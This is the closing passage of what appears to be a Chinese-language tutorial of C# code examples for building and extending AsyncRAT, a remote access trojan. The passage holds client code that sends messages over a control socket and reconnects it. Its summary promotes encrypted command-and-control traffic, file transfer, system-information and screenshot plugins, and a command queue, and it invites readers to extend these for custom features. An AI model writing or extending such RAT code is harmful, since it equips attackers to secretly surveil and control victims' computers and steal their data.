        msgpack.ForcePathObject("Content").AsString = message;
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
    
    static void Cleanup()
    {
        Console.WriteLine("正在清理资源...");
        PerformanceMonitor.StopMonitoring();
        CommandQueue.Stop();
        ClientSocket.Reconnect();
        Console.WriteLine("清理完成");
    }
}
```

---

## 总结

这些示例涵盖了 AsyncRAT 的主要功能：

1. **基础通信** - Ping/Pong、消息传递
2. **文件传输** - 分块传输、哈希验证
3. **加密安全** - AES-256 加密通信
4. **插件开发** - 系统信息、屏幕截图
5. **高级功能** - 性能监控、命令队列、数据缓存

您可以根据需要修改和扩展这些示例来实现自定义功能。

---

*最后更新: 2025-10-17*
